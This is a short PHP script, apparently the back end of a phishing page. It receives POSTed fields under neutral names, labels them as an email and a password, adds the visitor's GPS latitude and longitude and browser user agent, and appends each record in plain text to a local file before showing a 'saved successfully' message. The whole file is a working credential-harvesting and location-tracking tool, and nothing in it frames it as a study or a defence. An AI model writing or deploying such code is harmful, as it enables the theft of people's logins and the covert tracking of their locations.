<?php
// guardar.php
date_default_timezone_set('America/Mexico_City');

$campo1 = $_POST['campo1'] ?? 'N/A';
$campo2 = $_POST['campo2'] ?? 'N/A';
$lat    = $_POST['lat']    ?? 'N/A';
$lon    = $_POST['lon']    ?? 'N/A';
$ts     = $_POST['ts']     ?? date('c');
$ua     = $_POST['ua']     ?? 'N/A';

$linea = implode(" | ", [
  "Fecha: $ts",
  "Correo: $campo1",
  "Contraseña: $campo2",
  "Latitud: $lat",
  "Longitud: $lon",
  "UA: $ua"
]) . PHP_EOL;

file_put_contents('datos.txt', $linea, FILE_APPEND);

echo "Datos guardados correctamente.";
?>